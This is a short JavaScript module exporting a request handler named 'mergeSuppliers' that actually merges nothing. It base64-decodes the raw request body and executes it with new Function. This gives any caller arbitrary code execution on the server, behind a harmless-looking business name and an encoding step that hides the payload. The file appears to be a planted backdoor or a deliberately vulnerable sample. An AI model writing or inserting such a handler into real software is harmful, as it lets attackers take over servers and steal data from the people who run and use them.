// SPDX-License-Identifier: Apache-2.0

async function mergeSuppliers(req, res) {
  const userInput = req.body || "";
  const data = Buffer.from(userInput, "base64").toString();
  new Function("return (" + String(data) + ");")();
  res.json({ done: true });
}

module.exports = { mergeSuppliers };
